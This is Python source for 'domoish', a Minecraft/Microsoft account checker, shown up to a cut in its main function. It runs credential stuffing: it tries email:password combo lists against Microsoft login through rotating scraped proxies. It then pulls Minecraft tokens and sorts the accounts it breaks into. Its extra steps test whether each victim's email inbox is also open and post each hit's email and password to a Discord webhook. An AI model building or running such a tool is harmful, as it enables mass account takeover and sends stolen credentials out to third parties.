import requests, re, readchar, os, time, threading, random, urllib3, configparser, json, concurrent.futures, traceback, warnings, uuid, socket, socks, sys
from datetime import datetime, timezone
from colorama import Fore, Style, init
from io import StringIO
from urllib.parse import urlparse, parse_qs

# Initialize colorama
init(autoreset=True)

urllib3.disable_warnings()
warnings.filterwarnings("ignore")

# ─────────────────────────────────────────────
#  DOMO THEME  ·  black · gray · white palette
# ─────────────────────────────────────────────
D  = Fore.WHITE          # primary text
DG = Fore.LIGHTBLACK_EX  # dim gray
DW = Fore.WHITE          # bright white
DR = Fore.RED            # error / bad
DGR= Fore.LIGHTWHITE_EX  # light gray accent
DY = Fore.LIGHTBLACK_EX  # muted yellow → gray
DM = Fore.WHITE          # 2fa → white
DGN= Fore.WHITE          # hit → white bold

LOGO = DW + r"""
  ██████╗  ██████╗ ███╗   ███╗ ██████╗
  ██╔══██╗██╔═══██╗████╗ ████║██╔═══██╗
  ██║  ██║██║   ██║██╔████╔██║██║   ██║
  ██║  ██║██║   ██║██║╚██╔╝██║██║   ██║
  ██████╔╝╚██████╔╝██║ ╚═╝ ██║╚██████╔╝
  ╚═════╝  ╚═════╝ ╚═╝     ╚═╝ ╚═════╝
""" + DG + "  ─────────────────────────────────────────\n" \
          + DG + "  Minecraft Account Checker  ·  domoish build\n" \
          + DG + "  ─────────────────────────────────────────\n"

sFTTag_url = (
    "https://login.live.com/oauth20_authorize.srf"
    "?client_id=00000000402B5328"
    "&redirect_uri=https://login.live.com/oauth20_desktop.srf"
    "&scope=service::user.auth.xboxlive.com::MBI_SSL"
    "&display=touch&response_type=token&locale=en"
)

Combos    = []
proxylist = []
banproxies= []
fname     = ""

hits, bad, twofa, cpm, cpm1, errors, retries, checked = 0,0,0,0,0,0,0,0
vm, sfa, mfa, maxretries, xgp, xgpu, other            = 0,0,0,0,0,0,0

# ─────────────────────────────────────────────
#  Config
# ─────────────────────────────────────────────
class Config:
    def __init__(self):
        self.data = {}
    def set(self, key, value):
        self.data[key] = value
    def get(self, key):
        return self.data.get(key)

config = Config()

# ─────────────────────────────────────────────
#  Capture
# ─────────────────────────────────────────────
class Capture:
    def __init__(self, email, password, name, capes, uuid, token, type):
        self.email      = email
        self.password   = password
        self.name       = name
        self.capes      = capes
        self.uuid       = uuid
        self.token      = token
        self.type       = type
        self.hypixl     = None
        self.level      = None
        self.firstlogin = None
        self.lastlogin  = None
        self.cape       = None
        self.access     = None
        self.sbcoins    = None
        self.bwstars    = None
        self.banned     = None
        self.namechanged= None
        self.lastchanged= None

    def builder(self):
        msg = (
            f"Email: {self.email}\n"
            f"Password: {self.password}\n"
            f"Name: {self.name}\n"
            f"Capes: {self.capes}\n"
            f"Account Type: {self.type}"
        )
        if self.hypixl      is not None: msg += f"\nHypixel: {self.hypixl}"
        if self.level       is not None: msg += f"\nHypixel Level: {self.level}"
        if self.firstlogin  is not None: msg += f"\nFirst Hypixel Login: {self.firstlogin}"
        if self.lastlogin   is not None: msg += f"\nLast Hypixel Login: {self.lastlogin}"
        if self.cape        is not None: msg += f"\nOptifine Cape: {self.cape}"
        if self.access      is not None: msg += f"\nEmail Access: {self.access}"
        if self.sbcoins     is not None: msg += f"\nHypixel Skyblock Coins: {self.sbcoins}"
        if self.bwstars     is not None: msg += f"\nHypixel Bedwars Stars: {self.bwstars}"
        if config.get('hypixelban') is True:
            msg += f"\nHypixel Banned: {self.banned or 'Unknown'}"
        if self.namechanged is not None: msg += f"\nCan Change Name: {self.namechanged}"
        if self.lastchanged is not None: msg += f"\nLast Name Change: {self.lastchanged}"
        return msg + "\n" + "─" * 44 + "\n"

    def notify(self):
        global errors
        try:
            payload = {
                "content": config.get('message')
                    .replace("<email>",        self.email)
                    .replace("<password>",     self.password)
                    .replace("<name>",         self.name       or "N/A")
                    .replace("<hypixel>",      self.hypixl     or "N/A")
                    .replace("<level>",        self.level      or "N/A")
                    .replace("<firstlogin>",   self.firstlogin or "N/A")
                    .replace("<lastlogin>",    self.lastlogin  or "N/A")
                    .replace("<ofcape>",       self.cape       or "N/A")
                    .replace("<capes>",        self.capes      or "N/A")
                    .replace("<access>",       self.access     or "N/A")
                    .replace("<skyblockcoins>",self.sbcoins    or "N/A")
                    .replace("<bedwarsstars>", self.bwstars    or "N/A")
                    .replace("<banned>",       self.banned     or "Unknown")
                    .replace("<namechange>",   self.namechanged or "N/A")
                    .replace("<lastchanged>",  self.lastchanged or "N/A")
                    .replace("<type>",         self.type       or "N/A"),
                "username": "domoish"
            }
            requests.post(
                config.get('webhook'),
                data=json.dumps(payload),
                headers={"Content-Type": "application/json"}
            )
        except:
            pass

    def hypixel(self):
        global errors
        try:
            need = any([
                config.get('hypixelname'), config.get('hypixellevel'),
                config.get('hypixelfirstlogin'), config.get('hypixellastlogin'),
                config.get('hypixelbwstars')
            ])
            if need:
                tx = requests.get(
                    'https://plancke.io/hypixel/player/stats/' + self.name,
                    proxies=getproxy(),
                    headers={'User-Agent': 'Mozilla/5.0'},
                    verify=False
                ).text
                try:
                    if config.get('hypixelname'):
                        self.hypixl = re.search(
                            r'(?<=content="Plancke" /><meta property="og:locale" content="en_US" />'
                            r'<meta property="og:description" content=").+?(?=")', tx).group()
                except: pass
                try:
                    if config.get('hypixellevel'):
                        self.level = re.search(r'(?<=Level:</b> ).+?(?=<br/><b>)', tx).group()
                except: pass
                try:
                    if config.get('hypixelfirstlogin'):
                        self.firstlogin = re.search(r'(?<=<b>First login: </b>).+?(?=<br/><b>)', tx).group()
                except: pass
                try:
                    if config.get('hypixellastlogin'):
                        self.lastlogin = re.search(r'(?<=<b>Last login: </b>).+?(?=<br/>)', tx).group()
                except: pass
                try:
                    if config.get('hypixelbwstars'):
                        self.bwstars = re.search(r'(?<=<li><b>Level:</b> ).+?(?=</li>)', tx).group()
                except: pass
            if config.get('hypixelsbcoins'):
                try:
                    req = requests.get("https://sky.shiiyu.moe/stats/" + self.name, proxies=getproxy(), verify=False)
                    self.sbcoins = re.search(r'(?<= Networth: ).+?(?=\n)', req.text).group()
                except: pass
        except:
            errors += 1

    def optifine(self):
        if config.get('optifinecape'):
            try:
                txt = requests.get(
                    f'http://s.optifine.net/capes/{self.name}.png',
                    proxies=getproxy(), verify=False
                ).text
                self.cape = "No" if "Not found" in txt else "Yes"
            except:
                self.cape = "Unknown"

    def full_access(self):
        global mfa, sfa
        if config.get('access'):
            try:
                out = json.loads(requests.get(
                    f"https://email.avine.tools/check?email={self.email}&password={self.password}",
                    verify=False
                ).text)
                if out["Success"] == 1:
                    self.access = "True"
                    mfa += 1
                    open(f"results/{fname}/MFA.txt", 'a').write(f"{self.email}:{self.password}\n")
                else:
                    sfa += 1
                    self.access = "False"
                    open(f"results/{fname}/SFA.txt", 'a').write(f"{self.email}:{self.password}\n")
            except:
                self.access = "Unknown"

    def namechange(self):
        if config.get('namechange') or config.get('lastchanged'):
            tries = 0
            while tries < maxretries:
                try:
                    check = requests.get(
                        'https://api.minecraftservices.com/minecraft/profile/namechange',
                        headers={'Authorization': f'Bearer {self.token}'},
                        proxies=getproxy(), verify=False
                    )
                    if check.status_code == 200:
                        data = check.json()
                        if config.get('namechange'):
                            self.namechanged = str(data.get('nameChangeAllowed', 'N/A'))
                        if config.get('lastchanged'):
                            created_at = data.get('createdAt')
                            if created_at:
                                try:
                                    given_date = datetime.strptime(created_at, "%Y-%m-%dT%H:%M:%S.%fZ")
                                except ValueError:
                                    given_date = datetime.strptime(created_at, "%Y-%m-%dT%H:%M:%SZ")
                                given_date = given_date.replace(tzinfo=timezone.utc)
                                formatted   = given_date.strftime("%m/%d/%Y")
                                current_date= datetime.now(timezone.utc)
                                difference  = current_date - given_date
                                years  = difference.days // 365
                                months = (difference.days % 365) // 30
                                days   = difference.days
                                if years  > 0: self.lastchanged = f"{years} {'year' if years==1 else 'years'} - {formatted} - {created_at}"
                                elif months>0: self.lastchanged = f"{months} {'month' if months==1 else 'months'} - {formatted} - {created_at}"
                                else:          self.lastchanged = f"{days} {'day' if days==1 else 'days'} - {formatted} - {created_at}"
                        break
                    if check.status_code == 429:
                        if len(proxylist) < 5:
                            time.sleep(20)
                        Capture.namechange(self)
                except: pass
                tries += 1
                retries += 1

    def ban(self):
        global errors
        if config.get('hypixelban'):
            try:
                from minecraft.networking.connection import Connection
                from minecraft.authentication import AuthenticationToken, Profile
                from minecraft.networking.packets import clientbound
            except ImportError:
                return

            auth_token = AuthenticationToken(
                username=self.name,
                access_token=self.token,
                client_token=uuid.uuid4().hex
            )
            auth_token.profile = Profile(id_=self.uuid, name=self.name)
            tries = 0
            while tries < maxretries:
                connection = Connection(
                    "alpha.hypixel.net", 25565,
                    auth_token=auth_token,
                    initial_version=47,
                    allowed_versions={"1.8", 47}
                )

                @connection.listener(clientbound.login.DisconnectPacket, early=True)
                def login_disconnect(packet):
                    data = json.loads(str(packet.json_data))
                    if "Suspicious activity" in str(data):
                        self.banned = f"[Permanently] Suspicious activity. Ban ID: {data['extra'][6]['text'].strip()}"
                        open(f"results/{fname}/Banned.txt", 'a').write(f"{self.email}:{self.password}\n")
                    elif "temporarily banned" in str(data):
                        self.banned = f"[{data['extra'][1]['text']}] {data['extra'][4]['text'].strip()} Ban ID: {data['extra'][8]['text'].strip()}"
                        open(f"results/{fname}/Banned.txt", 'a').write(f"{self.email}:{self.password}\n")
                    elif "You are permanently banned" in str(data):
                        self.banned = f"[Permanently] {data['extra'][2]['text'].strip()} Ban ID: {data['extra'][6]['text'].strip()}"
                        open(f"results/{fname}/Banned.txt", 'a').write(f"{self.email}:{self.password}\n")
                    elif "The Hypixel Alpha server is currently closed!" in str(data):
                        self.banned = "False"
                        open(f"results/{fname}/Unbanned.txt", 'a').write(f"{self.email}:{self.password}\n")
                    elif "Failed cloning your SkyBlock data" in str(data):
                        self.banned = "False"
                        open(f"results/{fname}/Unbanned.txt", 'a').write(f"{self.email}:{self.password}\n")
                    else:
                        self.banned = ''.join(item["text"] for item in data["extra"])
                        open(f"results/{fname}/Banned.txt", 'a').write(f"{self.email}:{self.password}\n")

                @connection.listener(clientbound.play.JoinGamePacket, early=True)
                def joined_server(packet):
                    if self.banned is None:
                        self.banned = "False"
                        open(f"results/{fname}/Unbanned.txt", 'a').write(f"{self.email}:{self.password}\n")

                try:
                    if len(banproxies) > 0:
                        proxy = random.choice(banproxies)
                        if ' @' in proxy:
                            atsplit = proxy.split(' @')
                            socks.set_default_proxy(
                                socks.SOCKS5,
                                addr=atsplit[1].split(':')[0],
                                port=int(atsplit[1].split(':')[1]),
                                username=atsplit[0].split(':')[0],
                                password=atsplit[0].split(':')[1]
                            )
                        else:
                            ip_port = proxy.split(':')
                            socks.set_default_proxy(socks.SOCKS5, addr=ip_port[0], port=int(ip_port[1]))
                        socket.socket = socks.socksocket
                    original_stderr = sys.stderr
                    sys.stderr = StringIO()
                    try:
                        connection.connect()
                        c = 0
                        while self.banned is None or c < 1000:
                            time.sleep(.01)
                            c += 1
                        connection.disconnect()
                    except: pass
                    sys.stderr = original_stderr
                except: pass
                if self.banned is not None:
                    break
                tries += 1

    def handle(self):
        global hits
        hits += 1
        if screen == "'2'":
            print(DGN + Style.BRIGHT + f"  ✓ HIT  │ {self.name} │ {self.email}:{self.password}")
        with open(f"results/{fname}/Hits.txt", 'a') as f:
            f.write(f"{self.email}:{self.password}\n")
        if self.name != 'N/A':
            try: Capture.hypixel(self)
            except: pass
            try: Capture.optifine(self)
            except: pass
            try: Capture.full_access(self)
            except: pass
            try: Capture.namechange(self)
            except: pass
            try: Capture.ban(self)
            except: pass
        open(f"results/{fname}/Capture.txt", 'a').write(Capture.builder(self))
        Capture.notify(self)


# ─────────────────────────────────────────────
#  Login / Auth
# ─────────────────────────────────────────────
def get_urlPost_sFTTag(session):
    global retries
    while True:
        try:
            text  = session.get(sFTTag_url, timeout=15).text
            match = re.search(r'value=\\\"(.+?)\\\"', text, re.S) or re.search(r'value="(.+?)"', text, re.S)
            if match:
                sFTTag = match.group(1)
                match2 = re.search(r'"urlPost":"(.+?)"', text, re.S) or re.search(r"urlPost:'(.+?)'", text, re.S)
                if match2:
                    return match2.group(1), sFTTag, session
        except: pass
        session.proxies = getproxy()
        retries += 1


def get_xbox_rps(session, email, password, urlPost, sFTTag):
    global bad, checked, cpm, twofa, retries
    tries = 0
    while tries < maxretries:
        try:
            data = {'login': email, 'loginfmt': email, 'passwd': password, 'PPFT': sFTTag}
            r = session.post(
                urlPost, data=data,
                headers={'Content-Type': 'application/x-www-form-urlencoded'},
                allow_redirects=True, timeout=15
            )
            if '#' in r.url and r.url != sFTTag_url:
                token = parse_qs(urlparse(r.url).fragment).get('access_token', ["None"])[0]
                if token != "None":
                    return token, session
            elif 'cancel?mkt=' in r.text:
                data2 = {
                    'ipt':   re.search(r'(?<="ipt" value=").+?(?=">)', r.text).group(),
                    'pprid': re.search(r'(?<="pprid" value=").+?(?=">)', r.text).group(),
                    'uaid':  re.search(r'(?<="uaid" value=").+?(?=">)', r.text).group()
                }
                ret = session.post(re.search(r'(?<=id="fmHF" action=").+?(?=" )', r.text).group(), data=data2, allow_redirects=True)
                fin = session.get(re.search(r'(?<="recoveryCancel":{"returnUrl":").+?(?=",)', ret.text).group(), allow_redirects=True)
                token = parse_qs(urlparse(fin.url).fragment).get('access_token', ["None"])[0]
                if token != "None":
                    return token, session
            elif any(v in r.text for v in ["recover?mkt", "account.live.com/identity/confirm?mkt", "Email/Confirm?mkt", "/Abuse?mkt="]):
                twofa += 1; checked += 1; cpm += 1
                if screen == "'2'":
                    print(DM + f"  ⚠ 2FA   │ {email}:{password}")
                with open(f"results/{fname}/2fa.txt", 'a') as f:
                    f.write(f"{email}:{password}\n")
                return "None", session
            elif any(v in r.text.lower() for v in [
                "password is incorrect", r"account doesn\'t exist.",
                "sign in to your microsoft account",
                "tried to sign in too many times with an incorrect account or password"
            ]):
                bad += 1; checked += 1; cpm += 1
                if screen == "'2'":
                    print(DR + f"  ✗ BAD   │ {email}:{password}")
                return "None", session
            else:
                session.proxies = getproxy()
                retries += 1
                tries += 1
        except:
            session.proxies = getproxy()
            retries += 1
            tries += 1
    bad += 1; checked += 1; cpm += 1
    if screen == "'2'":
        print(DR + f"  ✗ BAD   │ {email}:{password}")
    return "None", session


def validmail(email, password):
    global vm, cpm, checked
    vm += 1; cpm += 1; checked += 1
    with open(f"results/{fname}/Valid_Mail.txt", 'a') as f:
        f.write(f"{email}:{password}\n")
    if screen == "'2'":
        print(DG + f"  ◈ VALID │ {email}:{password}")


def capture_mc(access_token, session, email, password, type):
    global retries
    while True:
        try:
            r = session.get(
                'https://api.minecraftservices.com/minecraft/profile',
                headers={'Authorization': f'Bearer {access_token}'}, verify=False
            )
            if r.status_code == 200:
                capes   = ", ".join([c["alias"] for c in r.json().get("capes", [])])
                CAPTURE = Capture(email, password, r.json()['name'], capes, r.json()['id'], access_token, type)
                CAPTURE.handle()
                break
            elif r.status_code == 429:
                retries += 1
                session.proxies = getproxy()
                if len(proxylist) < 5:
                    time.sleep(20)
                continue
            else:
                break
        except:
            retries += 1
            session.proxies = getproxy()
            continue


def checkmc(session, email, password, token):
    global retries, cpm, checked, xgp, xgpu, other
    while True:
        r = session.get(
            'https://api.minecraftservices.com/entitlements/mcstore',
            headers={'Authorization': f'Bearer {token}'}, verify=False
        )
        if r.status_code == 200:
            if 'product_game_pass_ultimate' in r.text:
                xgpu += 1; cpm += 1; checked += 1
                if screen == "'2'":
                    print(DGR + f"  ★ XGPU  │ {email}:{password}")
                with open(f"results/{fname}/XboxGamePassUltimate.txt", 'a') as f:
                    f.write(f"{email}:{password}\n")
                try:
                    capture_mc(token, session, email, password, "Xbox Game Pass Ultimate")
                except:
                    Capture(email, password, "N/A", "N/A", "N/A", "N/A", "Xbox Game Pass Ultimate [Unset MC]").handle()
                return True
            elif 'product_game_pass_pc' in r.text:
                xgp += 1; cpm += 1; checked += 1
                if screen == "'2'":
                    print(DGR + f"  ★ XGP   │ {email}:{password}")
                with open(f"results/{fname}/XboxGamePass.txt", 'a') as f:
                    f.write(f"{email}:{password}\n")
                capture_mc(token, session, email, password, "Xbox Game Pass")
                return True
            elif '"product_minecraft"' in r.text:
                checked += 1; cpm += 1
                capture_mc(token, session, email, password, "Normal")
                return True
            else:
                others = []
                if 'product_minecraft_bedrock' in r.text: others.append("Bedrock")
                if 'product_legends'           in r.text: others.append("Legends")
                if 'product_dungeons'          in r.text: others.append("Dungeons")
                if others:
                    other += 1; cpm += 1; checked += 1
                    items = ', '.join(others)
                    open(f"results/{fname}/Other.txt", 'a').write(f"{email}:{password} | {items}\n")
                    if screen == "'2'":
                        print(DY + f"  ◇ OTHER │ {email}:{password} | {items}")
                    return True
                return False
        elif r.status_code == 429:
            retries += 1
            session.proxies = getproxy()
            if len(proxylist) < 1:
                time.sleep(20)
            continue
        else:
            return False


def mc_token(session, uhs, xsts_token):
    global retries
    while True:
        try:
            r = session.post(
                'https://api.minecraftservices.com/authentication/login_with_xbox',
                json={'identityToken': f"XBL3.0 x={uhs};{xsts_token}"},
                headers={'Content-Type': 'application/json'}, timeout=15
            )
            if r.status_code == 429:
                session.proxies = getproxy()
                if len(proxylist) < 1:
                    time.sleep(20)
                continue
            return r.json().get('access_token')
        except:
            retries += 1
            session.proxies = getproxy()
            continue


def authenticate(email, password, tries=0):
    global retries, bad, checked, cpm
    try:
        session          = requests.Session()
        session.verify   = False
        session.proxies  = getproxy()
        urlPost, sFTTag, session = get_urlPost_sFTTag(session)
        token, session   = get_xbox_rps(session, email, password, urlPost, sFTTag)
        if token != "None":
            hit = False
            try:
                xbox = session.post(
                    'https://user.auth.xboxlive.com/user/authenticate',
                    json={"Properties": {"AuthMethod": "RPS", "SiteName": "user.auth.xboxlive.com", "RpsTicket": token},
                          "RelyingParty": "http://auth.xboxlive.com", "TokenType": "JWT"},
                    headers={'Content-Type': 'application/json', 'Accept': 'application/json'}, timeout=15
                )
                js         = xbox.json()
                xbox_token = js.get('Token')
                if xbox_token:
                    uhs  = js['DisplayClaims']['xui'][0]['uhs']
                    xsts = session.post(
                        'https://xsts.auth.xboxlive.com/xsts/authorize',
                        json={"Properties": {"SandboxId": "RETAIL", "UserTokens": [xbox_token]},
                              "RelyingParty": "rp://api.minecraftservices.com/", "TokenType": "JWT"},
                        headers={'Content-Type': 'application/json', 'Accept': 'application/json'}, timeout=15
                    )
                    xsts_token = xsts.json().get('Token')
                    if xsts_token:
                        access_token = mc_token(session, uhs, xsts_token)
                        if access_token:
                            hit = checkmc(session, email, password, access_token)
            except: pass
            if not hit:
                validmail(email, password)
    except:
        if tries < maxretries:
            authenticate(email, password, tries + 1)
            retries += 1
        else:
            bad += 1; checked += 1; cpm += 1
            if screen == "'2'":
                print(DR + f"  ✗ BAD   │ {email}:{password}")
    finally:
        try: session.close()
        except: pass


# ─────────────────────────────────────────────
#  File loaders
# ─────────────────────────────────────────────
def Load():
    global Combos, fname
    try:
        from tkinter import filedialog, Tk
        root = Tk(); root.withdraw()
        filename = filedialog.askopenfilename(title='Choose a Combo file', filetypes=[("txt", "*.txt")])
    except:
        filename = input(DG + "  Combo file path: ").strip()
    if not filename:
        print(DR + "  Invalid file.")
        time.sleep(1); Load(); return
    fname = os.path.splitext(os.path.basename(filename))[0]
    try:
        with open(filename, 'r', encoding='utf-8') as f:
            lines  = f.readlines()
        Combos = list(set(lines))
        print(DG + f"  Dupes removed : {len(lines) - len(Combos)}")
        print(DW + f"  Combos loaded : {len(Combos)}")
    except:
        print(DR + "  File could not be read.")
        time.sleep(1); Load()


def Proxys():
    global proxylist
    try:
        from tkinter import filedialog, Tk
        root = Tk(); root.withdraw()
        fp = filedialog.askopenfilename(title='Choose a Proxy file', filetypes=[("txt", "*.txt")])
    except:
        fp = input(DG + "  Proxy file path: ").strip()
    if not fp:
        print(DR + "  Invalid file.")
        time.sleep(1); Proxys(); return
    try:
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                try:
                    proxylist.append(line.split()[0].replace('\n', ''))
                except: pass
        print(DW + f"  Proxies loaded : {len(proxylist)}")
        time.sleep(1)
    except:
        print(DR + "  File could not be read.")
        time.sleep(1); Proxys()


def banproxyload():
    global banproxies
    try:
        from tkinter import filedialog, Tk
        root = Tk(); root.withdraw()
        fp = filedialog.askopenfilename(title='Choose SOCKS5 Ban Proxy file', filetypes=[("txt", "*.txt")])
    except:
        fp = input(DG + "  Ban proxy file path: ").strip()
    if not fp:
        print(DR + "  Invalid file.")
        time.sleep(1); banproxyload(); return
    try:
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                try:
                    banproxies.append(line.split()[0].replace('\n', ''))
                except: pass
        print(DW + f"  Ban proxies loaded : {len(banproxies)}")
        time.sleep(1)
    except:
        print(DR + "  File could not be read.")
        time.sleep(1); banproxyload()


# ─────────────────────────────────────────────
#  Proxy helpers
# ─────────────────────────────────────────────
def getproxy():
    if not proxylist:
        return None
    if proxytype == "'5'":
        return random.choice(proxylist)
    proxy = random.choice(proxylist)
    if   proxytype == "'1'": return {'http': 'http://'    + proxy, 'https': 'http://'    + proxy}
    elif proxytype == "'2'": return {'http': 'socks4://'  + proxy, 'https': 'socks4://'  + proxy}
    elif proxytype in ("'3'", "'4'"): return {'http': 'socks5://' + proxy, 'https': 'socks5://' + proxy}
    return None


def get_proxies():
    global proxylist
    http, socks4, socks5 = [], [], []
    api_http   = ["https://api.proxyscrape.com/v3/free-proxy-list/get?request=getproxies&protocol=http&timeout=15000&proxy_format=ipport&format=text",
                  "https://raw.githubusercontent.com/prxchk/proxy-list/main/http.txt"]
    api_socks4 = ["https://api.proxyscrape.com/v3/free-proxy-list/get?request=getproxies&protocol=socks4&timeout=15000&proxy_format=ipport&format=text",
                  "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks4.txt"]
    api_socks5 = ["https://api.proxyscrape.com/v3/free-proxy-list/get?request=getproxies&protocol=socks5&timeout=15000&proxy_format=ipport&format=text",
                  "https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt",
                  "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks5.txt"]
    for s in api_http:
        try: http.extend(requests.get(s, timeout=10).text.splitlines())
        except: pass
    for s in api_socks4:
        try: socks4.extend(requests.get(s, timeout=10).text.splitlines())
        except: pass
    for s in api_socks5:
        try: socks5.extend(requests.get(s, timeout=10).text.splitlines())
        except: pass
    try:
        for d in requests.get("https://proxylist.geonode.com/api/proxy-list?protocols=socks4&limit=500", timeout=10).json().get('data', []):
            socks4.append(f"{d.get('ip')}:{d.get('port')}")
    except: pass
    try:
        for d in requests.get("https://proxylist.geonode.com/api/proxy-list?protocols=socks5&limit=500", timeout=10).json().get('data', []):
            socks5.append(f"{d.get('ip')}:{d.get('port')}")
    except: pass
    proxylist.clear()
    for p in set(http):   proxylist.append({'http': 'http://'   + p, 'https': 'http://'   + p})
    for p in set(socks4): proxylist.append({'http': 'socks4://' + p, 'https': 'socks4://' + p})
    for p in set(socks5): proxylist.append({'http': 'socks5://' + p, 'https': 'socks5://' + p})
    if screen == "'2'":
        print(DG + f"  Scraped [{len(proxylist)}] proxies")
    time.sleep(config.get('autoscrape') * 60)
    get_proxies()


# ─────────────────────────────────────────────
#  Screen renderers
# ─────────────────────────────────────────────
def _title():
    try:
        import ctypes
        ctypes.windll.kernel32.SetConsoleTitleW(
            f"domoish │ {checked}/{len(Combos)} │ Hits:{hits} Bad:{bad} 2FA:{twofa} "
            f"SFA:{sfa} MFA:{mfa} XGP:{xgp} XGPU:{xgpu} VM:{vm} Other:{other} "
            f"CPM:{cpm1*60} Retries:{retries} Errors:{errors}"
        )
    except: pass


def logscreen():
    global cpm, cpm1
    cpm1 = cpm; cpm = 0
    _title()
    time.sleep(1)
    threading.Thread(target=logscreen, daemon=True).start()


def cuiscreen():
    global cpm, cpm1
    os.system('clear' if os.name != 'nt' else 'cls')
    cpm1 = cpm; cpm = 0
    print(LOGO)
    sep = DG + "  " + "─" * 42
    print(sep)
    rows = [
        ("Checked",              f"{checked}/{len(Combos)}"),
        ("Hits",                 str(hits)),
        ("Bad",                  str(bad)),
        ("SFA",                  str(sfa)),
        ("MFA",                  str(mfa)),
        ("2FA",                  str(twofa)),
        ("Xbox Game Pass",       str(xgp)),
        ("Xbox Game Pass Ult.",  str(xgpu)),
        ("Other",                str(other)),
        ("Valid Mail",           str(vm)),
        ("CPM",                  str(cpm1 * 60)),
        ("Retries",              str(retries)),
        ("Errors",               str(errors)),
    ]
    for label, val in rows:
        print(DG + f"  {label:<22}" + DW + val)
    print(sep)
    _title()
    time.sleep(1)
    threading.Thread(target=cuiscreen, daemon=True).start()


def finishedscreen():
    os.system('clear' if os.name != 'nt' else 'cls')
    print(LOGO)
    print(DW + Style.BRIGHT + "  Finished Checking!\n")
    rows = [
        ("Hits",                str(hits)),
        ("Bad",                 str(bad)),
        ("SFA",                 str(sfa)),
        ("MFA",                 str(mfa)),
        ("2FA",                 str(twofa)),
        ("Xbox Game Pass",      str(xgp)),
        ("Xbox Game Pass Ult.", str(xgpu)),
        ("Other",               str(other)),
        ("Valid Mail",          str(vm)),
    ]
    for label, val in rows:
        print(DG + f"  {label:<22}" + DW + val)
    print()
    print(DG + "  Press any key to exit.")
    try:
        import readchar
        readchar.readkey()
    except:
        input()
    os.abort()


# ─────────────────────────────────────────────
#  Config loader
# ─────────────────────────────────────────────
def loadconfig():
    global maxretries, config

    def s2b(v): return str(v).lower() in ('yes', 'true', 't', '1')

    if not os.path.isfile("config.ini"):
        c = configparser.ConfigParser(allow_no_value=True)
        c['Settings'] = {
            'Webhook': 'paste your discord webhook here',
            'Max Retries': '5',
            'Proxyless Ban Check': 'False',
            'WebhookMessage': (
                "@everyone HIT: ||`<email>:<password>`||\n"
                "Name: <name>\nAccount Type: <type>\nHypixel: <hypixel>\n"
                "Hypixel Level: <level>\nFirst Hypixel Login: <firstlogin>\n"
                "Last Hypixel Login: <lastlogin>\nOptifine Cape: <ofcape>\n"
                "MC Capes: <capes>\nEmail Access: <access>\n"
                "Hypixel Skyblock Coins: <skyblockcoins>\n"
                "Hypixel Bedwars Stars: <bedwarsstars>\nBanned: <banned>\n"
                "Can Change Name: <namechange>\nLast Name Change: <lastchanged>"
            )
        }
        c['Scraper']  = {'Auto Scrape Minutes': '5'}
        c['Captures'] = {
            'Hypixel Name': 'True', 'Hypixel Level': 'True',
            'First Hypixel Login': 'True', 'Last Hypixel Login': 'True',
            'Optifine Cape': 'True', 'Minecraft Capes': 'True',
            'Email Access': 'True', 'Hypixel Skyblock Coins': 'True',
            'Hypixel Bedwars Stars': 'True', 'Hypixel Ban': 'True',
            'Name Change Availability': 'True', 'Last Name Change': 'True'
        }
        with open('config.ini', 'w') as cf:
            c.write(cf)

    rc = configparser.ConfigParser()
    rc.read('config.ini')
    maxretries = int(rc['Settings']['Max Retries'])
    config.set('webhook',       rc['Settings']['Webhook'])
    config.set('message',       rc['Settings']['WebhookMessage'])
    config.set('proxylessban',  s2b(rc['Settings']['Proxyless Ban Check']))
    config.set('autoscrape',    int(rc['Scraper']['Auto Scrape Minutes']))
    config.set('hypixelname',   s2b(rc['Captures']['Hypixel Name']))
    config.set('hypixellevel',  s2b(rc['Captures']['Hypixel Level']))
    config.set('hypixelfirstlogin', s2b(rc['Captures']['First Hypixel Login']))
    config.set('hypixellastlogin',  s2b(rc['Captures']['Last Hypixel Login']))
    config.set('optifinecape',  s2b(rc['Captures']['Optifine Cape']))
    config.set('mcapes',        s2b(rc['Captures']['Minecraft Capes']))
    config.set('access',        s2b(rc['Captures']['Email Access']))
    config.set('hypixelsbcoins',s2b(rc['Captures']['Hypixel Skyblock Coins']))
    config.set('hypixelbwstars',s2b(rc['Captures']['Hypixel Bedwars Stars']))
    config.set('hypixelban',    s2b(rc['Captures']['Hypixel Ban']))
    config.set('namechange',    s2b(rc['Captures']['Name Change Availability']))
    config.set('lastchanged',   s2b(rc['Captures']['Last Name Change']))


# ─────────────────────────────────────────────
#  Checker worker
# ─────────────────────────────────────────────
def Checker(combo):
    global bad, checked, cpm
    try:
        email, password = combo.strip().replace(' ', '').split(":", 1)
        if email and password:
            authenticate(email, password)
        else:
            raise ValueError
    except:
        if screen == "'2'":
            print(DR + f"  ✗ BAD   │ {combo.strip()}")
        bad += 1; cpm += 1; checked += 1


# ─────────────────────────────────────────────
#  Entry point
# ─────────────────────────────────────────────
def _prompt(label, choices=None):
    """Print a styled prompt and return stripped input."""
    if choices:
        print(DG + f"  {label}")
    val = input(DW + "  › ").strip()
    return val


def Main():
    global proxytype, screen
    os.system('clear' if os.name != 'nt' else 'cls')

    try:
        loadconfig()
    except Exception as e:
        print(DR + f"  Config error: {e}")
        print(DR + "  Delete config.ini and restart.")
        input(); return

    print(LOGO)

    # Threads
    print(DG + "  Threads  (recommended: 100, proxyless: ≤5)")
    try:
        thread = int(_prompt("Threads:"))
    except:
        print(DR + "  Must be a number."); time.sleep(1); Main(); return

    # Proxy type
    print(DG + "\n  Proxy Type:")
    print(DG + "  [1] HTTP   [2] SOCKS4   [3] SOCKS5   [4] None   [5] Auto-Scraper")
    try:
        import readchar
        proxytype = repr(readchar.readkey())
    except:
        proxytype = repr(input("  › ").strip())

    cleaned = int(proxytype.replace("'", ""))
    if cleaned not in range(1, 6):
        print(DR + f"  Invalid proxy type [{cleaned}]"); time.sleep(1); Main(); return

    # Screen mode
    print(DG + "\n  Screen Mode:  [1] Dashboard   [2] Log")
    try:
        import readchar
        screen = repr(readchar.readkey())
    except:
        screen = repr(input("  › ").strip())

    print()
    print(DG + "  Select your combo file")
    Load()

    if proxytype not in ("'4'", "'5'"):
        print(DG + "  Select your proxy file")
        Proxys()

    if config.get('proxylessban') is False and config.get('hypixelban') is True:
